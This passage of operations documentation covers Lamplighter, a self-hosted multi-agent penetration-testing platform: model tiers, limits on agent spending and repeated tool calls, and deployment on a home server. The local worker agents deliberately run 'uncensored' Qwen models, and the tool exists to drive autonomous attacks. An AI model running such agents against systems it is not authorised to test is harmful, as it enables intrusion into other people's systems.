| `server/lamplighter_retention.go`, `server/lamplighter_retention_test.go` | M8: the hourly pruner. `LAMPLIGHTER_RETAIN_SERVER_LOGS_DAYS` (default 30), `LAMPLIGHTER_RETAIN_NOTIFICATIONS_DAYS` (default 90; an event with a pending delivery is kept), `LAMPLIGHTER_RETAIN_LLM_RECORDS_DAYS` (default 0, off); 0 keeps everything |
| `agent/lamplighter_filetools.go`, `agent/lamplighter_filetools_test.go` | M8: the file tools' 64 MiB per-file and 512 MiB per-Grep caps |
| `agent/lamplighter_bbot.go` | M8: the cap on intel facts per bbot ingest |
| `mcphttp/lamplighter_sse.go`, `mcphttp/lamplighter_sse_test.go` | M8: the capped SSE line reader |
| `traffic/hookvm/lamplighter_replace.go`, `traffic/hookvm/lamplighter_replace_test.go` | M8: the replacement size checks |
| `egress/lamplighter_evict.go`, `egress/lamplighter_evict_test.go` | M8: forgetting idle hosts |
| `server/lamplighter_mgmt.go`, `server/lamplighter_mgmt_test.go` | M8: the upload routes and the skill swap |
| `config/lamplighter_config_test.go` | M8: the IPv6 DSN |
| `web/src/lamplighter/api.ts`, `web/src/lamplighter/nav.ts` | Phase 1: API client (tiers, Find models, hosted-token cap) and the menu entry |
| `web/src/app/(main)/system/tiers/page.tsx` | Phase 1: the Model tiers page, with the hosted-token cap, Find models and the repeat limit |
| `boxpilot/lamplighter.yaml` | Phase 2: the BoxPilot private app `private-lamplighter` that runs Lamplighter on Big Box (Big Box, below) |
| `boxpilot/check-manifest.mjs`, `boxpilot/lib.mjs` | Phase 2: checks the manifest against ARTEX's Dockerfile and code, then with BoxPilot's own code: saved as Apps → Private apps saves it, listed by BoxPilot's catalog service, its host ports against every catalog manifest, its compose file rendered for both reaches. `npm --prefix boxpilot run check` |
| `boxpilot/render-compose.mjs` | Phase 2: writes the compose project BoxPilot's `renderCompose` makes of the manifest, optionally with another image, to try an image without BoxPilot |
| `boxpilot/package.json`, `boxpilot/package-lock.json`, `boxpilot/.gitignore` | Phase 2: the check's one dependency (`yaml` 2.9.1, as BoxPilot and Porchlight use); a BoxPilot checkout at `boxpilot/.boxpilot` is ignored |
| `.github/workflows/lamplighter-boxpilot.yml` | Phase 2: runs the manifest check on every pull request and push to `main`, against BoxPilot v1.254.0 (`67b81f6`) |
| `.github/workflows/lamplighter-image.yml` | Phase 2: on a `lamplighter-v<version>` tag (or by hand with a version), builds ARTEX's image and `Dockerfile.lamplighter` for linux/amd64 in one bake run, pushes `ghcr.io/aes256afro/lamplighter:<version>`, checks that an anonymous pull is refused, prints the digest to pin, and starts the pushed image from BoxPilot's rendered compose file to check it turns healthy and logs its setup token. Never replaces a published version |

## Settings outside the files

| Where | Setting | Since |
| --- | --- | --- |
| GitHub, `AES256Afro/Lamplighter` | Workflow `bot` disabled: it needs `DEEPSEEK_API_KEY` and answers as BaaRai's project | 2026-11-22 |
| GitHub, `AES256Afro/Lamplighter` | Workflow `release` disabled: a `v*` tag would start it, and its last step needs a publicly pullable image | 2026-11-22 |
| GitHub, `AES256Afro/norma-mirror` | Private mirror of `github.com/BaaRai/Norma` (branches and tags; Norma has no workflows). `go.mod` still uses `replace github.com/Autumn-27/norma => github.com/BaaRai/Norma v0.4.11`; switch to the mirror only if BaaRai/Norma disappears | 2026-11-22 |
| GitHub, `AES256Afro/Lamplighter` | About text: "Lamplighter: self-hosted multi-agent penetration testing. Built on ARTEX (github.com/BaaRai/ARTEX), AGPL-3.0." | 2026-11-22 |
| GitHub, `AES256Afro/Lamplighter` | Optional secret `LAMPLIGHTER_UPSTREAM_TOKEN`: a fine-grained token for this repository with Contents, Pull requests and Workflows read/write, so the weekly workflow can push a merge that changes `.github/workflows` and open a PR that CI runs on. Without it the workflow opens an issue instead | not set |
| Git remote `upstream` | `github.com/BaaRai/ARTEX`, pushes disabled. ARTEX's tags are never pushed to `origin` | 2026-11-22 |
| GitHub, package `ghcr.io/aes256afro/lamplighter` | Private container package, created by the `lamplighter-image` workflow's first push. Images are tagged with Lamplighter's version, never `latest` | 2026-11-23 |
| Git tag `lamplighter-v0.1.0` | On `c0c2eca`, the source of image 0.1.0. Lamplighter's own tags start with `lamplighter-v`; ARTEX's `v*` pattern would start ARTEX's disabled `release` workflow | 2026-11-23 |
| Big Box, BoxPilot | The private catalog entry `private-lamplighter` and the registry sign-in to `ghcr.io`; the owner's (Big Box, below). Neither is in a BoxPilot machine snapshot (BoxPilot ADR-019): a rebuilt server needs the manifest added and the sign-in made again, with a new token | not yet |

## Running it

```
docker compose up -d --build
```

`.env` (from `.env.example`) sets `COMPOSE_FILE=docker-compose.lamplighter.yml`, which runs on its own;
without it, `docker compose` would start ARTEX's `docker-compose.yml` instead.

`lamplighter:local` is 8.97 GB on this computer (arm64), against 7.98 GB for ARTEX's image,
measured 2026-11-22. NetExec is built in its own stage with a Rust toolchain, because
aardwolf, which it needs, publishes no arm64 wheel; only `/opt/netexec` reaches the final image.

A model on LM Studio or Ollama needs no API key. ARTEX's `openai` format refuses a profile without
a key (`agent/provider.go`, `NeedsAPIKey`); its `ollama` format is the keyless one, speaks the
OpenAI protocol and appends `/v1` to the base URL, so it also fits LM Studio, vLLM and llama.cpp.

Two System Settings are off by default and must be on for a finding to carry captured traffic:
**traffic capture** (`traffic_capture`; without it agents get no recording proxy and nothing is
recorded) and **agent traffic binding** (`agent_traffic_binding`; without it the
`bind_finding_traffic` tool refuses).

LM Studio loads a model on first use with its default context length. Load it with a larger
window and give the profile the same size, so ARTEX compacts before the model overflows, for
example `lms load <model> -c 65536` and `context_window_k` 64.

`scripts/lamplighter-backup.sh` writes the database, `data/` and `keys/` as three files with one
timestamp, and `scripts/lamplighter-restore.sh <timestamp>` puts them back; see
[OPS.md](OPS.md#3-backup-and-restore). ARTEX's `scripts/backup.sh` alone dumps the database, adds
`data/` with `--with-data` and never archives `keys/`, whose `secret.key` decrypts the API keys
stored in profiles. `backups/` is git-ignored.

## Sessions and exposure (M4)

- **Sign out** ends the session on the server: the token's hash is kept (setting
  `lamplighter.revoked_sessions`) until the token would have expired. **Sign out everywhere**
  (user menu) ends every session, the extension's included, by moving the password version on.
- **Extension token** (user menu) issues a 30-day token that can only `POST /api/traffic/ingest`.
  Paste it into the extension instead of the console's own token. On Save the extension asks for
  access to that one address.
- **CORS** is off. The console is served from the API's own origin. `next dev` needs it for its
  event streams, which go straight to `:8787`: `dev.sh` sets `LAMPLIGHTER_CORS_ORIGINS=*`; set it to
  a comma-separated list of origins, or `*`, when running `next dev` some other way.
- **SOCKS5** clients off this machine need the password in `LAMPLIGHTER_SOCKS5_PASSWORD`, with any
  username. Unset, they are refused. Loopback clients are unchanged.
- **Email** is not sent unencrypted unless the channel's **Allow unencrypted** switch is on or the
  SMTP server is on this machine.
- The sign-in routes take `application/json` only, and the sign-in limiter counts an IPv6 client
  by its /64.

## Model tiers (Phase 1)

System > Model tiers sets three profiles. On this Mac, until a video card and more memory are
added, the local tiers use only Qwen 4B and 9B uncensored models (owner, 2026-11-23): strong is
Qwen3.5 9B (`TheCluster/Qwen3.5-9B-Uncensored-HauhauCS-Aggressive-MLX-mxfp4`), fast is Qwen3.5 4B
(`HauhauCS/Qwen3.5-4B-Uncensored-HauhauCS-Aggressive`, Q4_K_M GGUF, 2,707,513,696 bytes,
SHA-256 `79e28eca…2a962741` as Hugging Face publishes it; profile #5). Both are loaded in LM
Studio with a 65,536-token context and their profiles say `context_window_k` 64.

The 4B profile has `reasoning_effort` set to `none`. It was set after ARTEX's profile test failed
three times with this model ("the model returned no content"). The reasoning stream was
not the cause: norma decodes `reasoning_content` and the answer after it correctly. ARTEX's test
(`TestConnection`) passes norma an empty tool list, but norma v0.4.11 still adds four
background-task tools (`TaskOutput`, `TaskStop`, `TaskList`, `Monitor`) unless
`DisableBackgroundTasks` is set. After reasoning that it should output OK, the 4B model called
`TaskOutput` or `TaskStop` instead in 4 of 8 tests on 2026-11-23, and with `MaxTurns: 1` the run
ends after that tool turn with no text. Lamplighter now sets `DisableBackgroundTasks` in the test
(hook table), and the 4B model with reasoning on then passed 10 of 10 tests (31 to 349
`reasoning_content` chunks, then "OK"). The test no longer needs `reasoning_effort: "none"`.
LM Studio ignores ARTEX's `thinking: {type: disabled}` and `chat_template_kwargs` for this model
but honours `reasoning_effort: "none"`, which stops the reasoning (the test then took 47-92 ms).
The 9B build streams no reasoning and passed the test before the fix. The LLM page's effort list
has no `none`, so editing profile #5 there clears it: set it again through
`POST /api/llm/profiles` with `"reasoning_effort": "none"`.

Find models reads LM Studio's `/api/v0/models` for the context each model is loaded with, shows it,
and gives a profile it creates that `context_window_k` (loaded tokens / 1024). It flags a model that
is not loaded (LM Studio would load it with its default context), one loaded with less than ARTEX's
32K floor, and an existing profile whose `context_window_k` differs from the loaded context. A
server that does not answer `/api/v0/models` (Ollama, vLLM) leaves the profile at ARTEX's 200K
default, and the page says so.

Saving binds:

| Tier | Agents |
| --- | --- |
| Frontier | `planner`, `goals`, `mainagent` |
| Local, strong | `worker`, `retester` |
| Local, fast | `reporter` |

These are the same bindings System > Agents edits (`agents.llm_profile_id`), so ARTEX's order at
run time is unchanged: agent binding, then the task's chain, then the active profile. Side
questions choose a profile per question and have no binding.

A save moves only what changed (M5). A tier whose profile changed rebinds its agents that were
unbound or on the tier's previous profile; an agent bound to another profile on System > Agents
keeps it, and the page marks it "bound to …". A tier set to none unbinds the agents that were on
it. A tier that did not change binds only its unbound agents, so changing a switch or the repeat
limit moves no binding.

- **Fallback** turns on ARTEX's failover pool and its bound-agent fallback
  (`llm_pool_enabled`, `llm_pool_bind_fallback`) and makes the frontier profile the active one.
  ARTEX's pool then tries the active profile first when a bound profile fails, and after it every
  profile not marked "exclude from failover", local or hosted. Agents outside the tiers (`auto`,
  `pentest`, custom ones) follow the active profile, so they use the frontier too. Turning it on
  records the failover settings and active profile it found (setting
  `lamplighter_tiers_pool_before`); turning it off puts them back.
- **Escalation**: when a worker step ends with no fact, asset or finding written, the worker is
  bound to a local tier's profile, and the run was not paused, cancelled, stopped by the planner,
  settled by a timeout or driven by a human message, the step runs once more with every call pinned
  to the frontier profile. The step gets two activity notes: why it escalated, and what the
  escalated run wrote back. The rerun resumes the step's transcript (ARTEX resumes a re-run
  intent), compacted to the local profile's context window, so the frontier model sees what was
  tried. A step whose calls a hosted profile already served (the pool fell back to it) is not
  escalated; its activity says so. The recorder reports each call's profile to the run
  (`llmrec.WithServedNote`). The escalated run still takes its streaming switch and output cap from
  the worker's local profile.
- **Repeat guard** (on by default): within one worker run, the guard counts identical tool calls in
  a row, meaning the same tool with the same input, compared as JSON with its keys sorted. With the
  default limit, 8, calls 1 to 8 run and call 9 is refused with a reminder to change course or write
  back and finish. The next call refused that way in the same run, whether it repeats the same call
  or ends a later streak, ends the run. Waiting calls (`sleep`, `TaskOutput`, `TaskList`) are not
  counted and do not break a streak. Each run of a step (the first run, a model_error rerun, the
  escalated run) starts from zero. A run the guard ends that wrote nothing back on a local tier is
  escalated like any other empty step; otherwise the step settles `blocked`, ARTEX's state for a run
  that ended with an error. The step's activity records the refusal and the end, and the run's
  result names the guard as the cause. The limit is `repeat_limit` in the tiers setting: 0 (empty
  on the page) is the default, -1 turns the guard off, otherwise 2 to 1000. It covers worker runs
  only: the planner, the main agent and the retester do not pass through it. On 2026-11-22 a Qwen
  3.5 9B worker sent one curl command 99 times in a row and was stopped only by its run limit
  (`run_seconds`, 1200); the guard refuses the 9th such call and, if the 10th repeats it, ends the
  run.
- **Find models** asks `/v1/models`, then Ollama's `/api/tags`, at four fixed addresses
  (`127.0.0.1` and `host.docker.internal`, ports 1234 and 11434) and at addresses the owner adds
  (at most 32). The fixed ones are dialled as code-owned exact `host:port`, as ARTEX does for its
  default Ollama address; added ones pass ARTEX's model URL guard, so a private one must also be in
  `LAMPLIGHTER_LLM_PRIVATE_ENDPOINTS`. Profiles it creates use the keyless `ollama` format and, for LM
  Studio, the context the model is loaded with.

Cost notes, measured 2026-11-22 with the planner on Claude Sonnet 5.5 and workers on Qwen 3.5 9B:

- ARTEX's run budget (`LAMPLIGHTER_TASK_BUDGET_TOKENS`) is global and counts every token in a task,
  local ones too. One Qwen worker step on Juice Shop used 46 calls and 1,314,427 input tokens,
  so a 1,000,000 cap stopped that task (task 5) before its planner's next round. A cap meant for
  hosted spend only works when the workers are not local. The hosted-token cap (next section)
  counts hosted calls only.
- Escalation spends frontier credits without asking. In task 5 a Qwen step that wrote nothing
  escalated and Claude finished it in 3 calls (89,874 input tokens). In task 6, where the worker's
  local server was down on purpose, the whole task cost 15 Claude calls and 318,722 input tokens.

Checked live on 2026-11-23 (task 7, repeat limit 2 and hosted cap 40,000 for the test): the Qwen
worker sent one `curl` twice; the third call was refused with a reminder (01:41:30 UTC), the fourth
ended the run (01:41:32), the empty step escalated to Claude, and at 53,929 hosted tokens the cap
refused the escalated worker's and the planner's next calls (01:42:08); the step settled as
`blocked`. Each action left a note in the task's activity. Afterwards: repeat limit back to the
default 8, hosted cap 1,000,000 tokens per task.

## Hosted-token cap

System > Model tiers sets **hosted tokens per task**; 0 turns it off. It is stored in the settings
row `lamplighter_hosted_tokens_per_task` and read before every call, so a change applies to the
next call of every running task. It counts only calls served by hosted profiles: those in the
`anthropic`, `openai` and `openai-responses` formats whose address is not this machine, a private
network (10/8, 172.16/12, 192.168/16, fc00::/7), a tailnet (100.64/10, `*.ts.net`) or a local
name (`localhost`, `host.docker.internal`, `*.local`, `*.lan`, a name without dots). Calls to
`ollama`-format profiles, and to an `openai`-format profile pointed at LM Studio on this machine,
are neither counted nor refused (M5). The page lists the hosted tokens of the 20 most recent tasks
that used any, and reaching the cap sends a message to every enabled notification channel.

- **Counting.** A task's hosted tokens are the input plus output tokens of its `llm_usage` rows
  whose `profile_name` is a profile now in a hosted format, over every agent lane. Input plus
  output is the sum ARTEX's own budget uses (`TaskLLMSpend`). ARTEX writes one row per call, named
  after the profile that served it (a failover-chain member included), so the count survives a
  restart. Rows of a profile that is renamed, deleted or switched to `ollama` stop counting.
- **Refusing.** Before each call by a task's goals, planner, main agent or worker, an escalated
  run included, Lamplighter reads the cap. Once the task's hosted tokens are at or over it, a call
  whose profile is hosted is refused before anything is sent. The refusal is not a provider
  failure: no same-provider retry, no breaker trip, no move along the task's profile chain, and a
  worker step it ends is not rerun as a model error. In a failover chain (Fallback on, or ARTEX's
  pool for the active profile) the hosted profiles are skipped and the chain's local profiles serve
  the call; a chain with no local profile is refused.
- **Overshoot.** The cap is checked before each call, so the call that crosses it completes, and
  calls running at the same time can each cross it.
- **Escalation** is not started when the frontier profile is hosted and the task has reached the
  cap; the step's activity says so, with the tokens used and the cap. An escalated run that reaches
  the cap mid-run has its next call refused.
- **Record.** The first refused or skipped hosted call at a given cap writes one note in the task's
  activity (worker `system`): hosted tokens used, the number of calls, the cap, and that local
  calls continue. Raising the cap and reaching it again writes another; so does the first refusal
  after a restart. Every refusal is logged as `[lamplighter] task N: refused a call by agent …`.
- **What the task does then.** Local worker steps already queued still run. A planner on a hosted
  profile with no local fallback has every round refused, so it plans no new steps: a task with a
  timeout settles at its deadline as ARTEX does, one without waits. After the cap is raised, the
  planner's next round plans again. Rounds start on triggers such as a worker finishing, and at
  the planner heartbeat, 10 minutes unless the task sets longer.
- **Not refused.** Calls outside those four task runtimes: side questions, the reporter and
  retester conversations, the intercept judge. A side question about a task records the task's id,
  so its hosted tokens count toward that task. An environment-only configuration (no profile) is
  neither counted nor refused.
- ARTEX's `LAMPLIGHTER_TASK_BUDGET_TOKENS` is separate and still counts every token, local ones too.
  Leave it unset to cap only hosted spend.

Measured 2026-11-22 with the cap's own query on this Mac's database: task 5 used 123,527 hosted
tokens in 6 calls (121,216 input and 2,311 output, Claude Sonnet 5.5, profile #4), and task 6
used 321,531 in 15 calls (318,722 input, 2,809 output). A hosted cap of 1,000,000 would have
stopped neither. ARTEX's budget at 1,000,000 stopped task 5 because it counts Qwen's calls too;
the task's Qwen rows total 71 calls and 1,911,964 input tokens.

## Big Box (Phase 2)

On Big Box, Lamplighter is BoxPilot private app `private-lamplighter` (BoxPilot M71, ADR-019,
released in v1.247.0). The manifest is `boxpilot/lamplighter.yaml`. No ARTEX file changed for it;
every file is Lamplighter's own (table above).

### What BoxPilot runs

| Part | What |
| --- | --- |
| Image | `ghcr.io/aes256afro/lamplighter:0.1.0@sha256:85f153ab780b016793a6e0d342e0fe8e68c83082c8abbd975464a9f526cf8cd0`, a private package: an index of the linux/amd64 image and its build provenance, built by the `lamplighter-image` workflow from tag `lamplighter-v0.1.0` (run 45111204979, 2026-11-23) |
| Database | PostgreSQL 16.15 (`postgres:16.15-alpine`, pinned by the same digest 11 apps in BoxPilot's catalog use) as the helper container `postgres`. Database and user `artex`, as in ARTEX's compose file; BoxPilot generates the password |
| Page | Host port 8791, 8787 in the container. Tailnet only by default: bound to 127.0.0.1 and published by Tailscale Serve over HTTPS |
| Recording proxy | Host port 8792, 8788 in the container. On 127.0.0.1 only, whatever reach is picked, because the proxy takes no credentials. `tailnet: unchanged` keeps Tailscale Serve off it: BoxPilot fronts every loopback TCP port whose tailnet mode is the default `serve` |
| Folders | `data/` (`/app/data`) and `keys/` (`/app/keys`), and the database's `db/`, in the app's folder on Big Box, `/var/lib/boxpilot-managed/catalog/private-lamplighter/`. BoxPilot's app backups carry all three, with the app's `.env` |
| Health | The image's HEALTHCHECK, `GET /api/ready`, which answers 200 once the page and PostgreSQL answer. BoxPilot waits up to 300 seconds. `start.sh` keeps the container running while ARTEX restarts, so "running" alone would not show a server that cannot start |
| Stopping | 40 seconds' grace. ARTEX takes up to 10 seconds to close its page and 15 more to let running tasks stop (`cmd/artex/main.go`); Docker's default is 10 |
| Settings | Noise profile (Quiet to start; a profile saved under System → Settings wins), model servers on private addresses (`host.docker.internal:11434`, Big Box's Ollama), and the fixed database and key-folder settings |
| Reaches | `host.docker.internal` is the host gateway, where Big Box's Ollama (11434), SearXNG (8089) and ntfy (8093) publish their ports. Those three default to Home network reach, which BoxPilot publishes on every address. An app switched to Tailnet only listens on 127.0.0.1, which this container cannot reach |

Ports: ARTEX's 8787 is BoxPilot's own port. 8791 and 8792 are used by none of the 176 manifests in
BoxPilot's catalog at v1.254.0, as host or container ports. The plan's list (section 6) is older:
8790 (BaselineWatch), 8795 (OpenPlaud), 8796 (Plaud2Claude), 8797 and 8798 (TheySpy) are taken
now. The check reads the catalog again on every run.

`LAMPLIGHTER_SECRET_KEY` is not set. ARTEX accepts it only as 32 bytes in standard base64 or hex
(`db/secrets.go`, `parseSecretKey`), and a secret BoxPilot generates is 24 bytes in base64url,
which ARTEX would refuse at start. Unset, ARTEX writes `keys/secret.key` on first start, and
BoxPilot backs it up with the database it unlocks. Restore them together.

**Architecture.** Big Box runs Ubuntu 26.04; its processor architecture is not recorded in this
repository, BoxPilot's or Porchlight's. BoxPilot's virtualization guide installs
`qemu-system-x86` and OVMF on Ubuntu 26.04, which points to x86-64 but does not prove it. The image
is built for linux/amd64 only. On Big Box, `dpkg --print-architecture` prints `amd64` if it fits.
If it prints `arm64`, the app fails to start with "exec format error", and the image workflow
needs an arm64 build, which it does not have yet.

### Checks

- `npm --prefix boxpilot ci`, then `BOXPILOT_DIR=<a BoxPilot checkout> npm --prefix boxpilot run check`
  (default `../BoxPilot` beside this repository). CI runs it in `lamplighter-boxpilot` against
  BoxPilot v1.254.0, where a missing checkout fails the job. Against this repository it checks the
  ports and folders against ARTEX's `Dockerfile` (`CMD`, `VOLUME`), that no folder hides
  `/app/skills`, the HEALTHCHECK, the stop grace against ARTEX's shutdown timeouts, that every
  setting is one ARTEX's Go code reads, the noise profiles against `egress/egress.go`, the
  database settings against the helper's, and that the notes quote the words `server/auth.go`
  prints before the setup token. With BoxPilot's code it saves the manifest the way Apps →
  Private apps does, lists it through BoxPilot's catalog service, checks its host ports against the
  catalog, and renders its compose file for both reaches.
- Each of these was made to fail on purpose on 2026-11-23 and was reported: the proxy left on
  Tailscale Serve, the proxy on the home network, port 8790 (BaselineWatch's), port 8787, a
  generated `LAMPLIGHTER_SECRET_KEY`, a folder over `/app/skills`, an id without `private-`, a
  misspelled setting, a 20-second stop grace, a field BoxPilot does not know, and a database user
  that differs from Lamplighter's.
- Run on this Mac on 2026-11-23: an arm64 image built from this tree, started from the compose file
  BoxPilot's `renderCompose` makes of the manifest (Tailnet only reach). Healthy 16 seconds after
  start on an empty database. ARTEX exited twice while PostgreSQL created its database, and
  `start.sh` restarted it each time; it connected about 3 seconds in. The setup token was on line
  48 of 55, and BoxPilot's own `redactLine`, which the Logs tab applies, left it intact. A restart
  printed a new token and was healthy again in 7 seconds, with a clean shutdown logged. The proxy
  was on 127.0.0.1:8792, `keys/` held `jwt.key` and `secret.key` (both 0600), and
  `host.docker.internal` resolved inside the container.
- The image workflow, run 45111204979 on 2026-11-23 for `lamplighter-v0.1.0`: the build job, both
  images built and pushed, took 11 minutes 36 seconds; an anonymous request for the image got HTTP 401, so the package is private. Its
  smoke job pulled the pushed image on GitHub's amd64 runner and started it from the compose file
  BoxPilot's `renderCompose` makes of the manifest: healthy 5 seconds after start, `/api/ready`
  answered `{"ready":true}`, the page's title is Lamplighter's, the setup token was in the last 200
  log lines, the startup line read "Lamplighter (ARTEX 0.7.0+lamplighter.0.1.0)", the proxy was on
  127.0.0.1:8792 only, the container ran x86_64, and `host.docker.internal` resolved to
  172.17.0.1, the Docker bridge's gateway.

### The owner's steps

Only the owner does these. Nobody else types, stores or asks for the token.

1. **A token that can read packages.** GitHub → Settings → Developer settings → Personal access
   tokens → Tokens (classic) → Generate new token (classic). Scope `read:packages` only, with an
   expiry date. Classic, because GitHub's container registry takes only classic tokens ("GitHub
   Packages only supports authentication using a personal access token (classic)", GitHub's
   "Working with the Container registry").
2. **Sign BoxPilot in to the registry.** On Big Box: BoxPilot → Apps → Private apps → Registry
   sign-in → Sign in to a registry. Registry `ghcr.io`, User name `AES256Afro`, Token: the token
   from step 1. Sign in, and approve. BoxPilot checks the token with `docker login` before keeping
   it, keeps it readable by root only, and gives it only to private apps' downloads.
3. **Add the app.** Same tab → Add or replace: paste `boxpilot/lamplighter.yaml` from `main`, or
   use "Or choose a file". The preview shows `private-lamplighter`, Lamplighter and the image with
   its digest. Add, type the id `private-lamplighter`, and approve.
4. **Install.** Apps → Lamplighter (marked private) → Install. Keep Tailnet only. The image is large:
   the arm64 build on the Mac is 9.07 GB unpacked; the amd64 download was not measured. The
   manifest's risk is high, so BoxPilot asks for approval at that tier.
5. **First sign-in.** Open the page from the app's sheet (`https://<Big Box's tailnet name>:8791`).
   It asks for the setup token and a password of at least 12 characters. The token is in the app's
   Logs: the line "Setup token for the /setup page". If it has scrolled out of the last 200 lines,
   restart the app: each start prints a new token until a password is set.
6. **Settings in Lamplighter.** Big Box has its own database, so nothing set on the Mac carries over.
   1. System → Settings: turn on **Traffic capture** and **Automatic agent traffic binding**.
      Without them no finding carries captured traffic.
   2. **Ollama's context.** BoxPilot's Ollama app sets no context length, so Ollama uses its
      default, which its documentation gives as 4k tokens on a machine with less than 24 GiB of
      video memory; Big Box has no video card yet. ARTEX needs at least 32K, and the OpenAI-format
      API that Lamplighter's `ollama` profiles use cannot ask Ollama for more. Pull the models in
      BoxPilot → Ollama → Models (on the Mac the local tiers are Qwen3.5 9B and 4B uncensored;
      Porchlight already uses `hf.co/hauhaucs/qwen3.5-9b-uncensored-hauhaucs-aggressive:Q4_K_M`),
      then make a variant of each with a 32K context. In a shell on Big Box, for the 9B model:
      `sudo docker exec bp-ollama sh -c 'printf "FROM hf.co/hauhaucs/qwen3.5-9b-uncensored-hauhaucs-aggressive:Q4_K_M\nPARAMETER num_ctx 32768\n" > /tmp/Modelfile && ollama create qwen3.5-9b-uncensored-32k -f /tmp/Modelfile'`,
      and the same for the 4B model under its own name. A variant is kept in Ollama's models
      folder, so BoxPilot's updates of the Ollama app keep it; an edit to the Ollama app's compose
      file would not survive its next update. Not yet tried on Big Box: `sudo docker exec bp-ollama
      ollama ps` shows the context and memory a loaded model runs with.
   3. System → LLM: a profile for the frontier model (Anthropic, `claude-sonnet-5-5`, as on the
      Mac), with the API key typed there by the owner.
   4. System → Model tiers → Find models. It asks `host.docker.internal:11434` and lists Big Box's
      Ollama models. Make profiles for the 32K variants and set each profile's context
      (`context_window_k`) to 32: Find models cannot read Ollama's context and leaves ARTEX's
      default of 200K. Then the tiers: frontier Claude, strong Qwen 9B, fast Qwen 4B. Hosted
      tokens per task: 1,000,000, as on the Mac.
   5. **SearXNG as a search tool.** On Big Box, in SearXNG's Configuration folder
      (`/var/lib/boxpilot-managed/catalog/searxng/config/settings.yml`), add `json` under
      `search:` → `formats:` (keep `html`), and restart SearXNG; until then it refuses
      `format=json`. In Lamplighter: System → Tools → Create custom tool. Key
      `web_search`; kind "http (API request)"; Method GET; URL
      `http://host.docker.internal:8089/search?format=json&q={query}`; Parameter JSON Schema
      `{"type":"object","properties":{"query":{"type":"string","description":"Search terms, URL-encoded: spaces as +, other reserved characters as %XX"}},"required":["query"]}`;
      a description such as "Searches the web through Big Box's SearXNG and returns JSON results".
      Lamplighter puts `{query}` into the URL as written, without encoding it, hence the
      description. Bind agents (worker, planner), then Test run. A task that runs with the target
      gate on treats `host.docker.internal:8089` like any address outside its scope and asks for
      approval.
   6. **ntfy for alerts.** System → Notifications → Add notification channel: Generic Webhook,
      Target URL `http://host.docker.internal:8093/` (ntfy's root, which takes JSON), HTTP method
      POST, Body template
      `{"topic": "lamplighter", "title": "Lamplighter", "message": {{json .Title}}}`.
      Lamplighter's webhook sends only JSON, and ntfy reads JSON only at its root, with the topic
      inside. `.Title` is "[🟠 High] <finding>" (the severity's label), or "Vulnerability digest ·
      N total" for a digest.
      Send test message, and subscribe to the topic `lamplighter` in the ntfy app.
7. **Done when** (plan, section 6): a task on Big Box runs with its workers on Big Box's models.
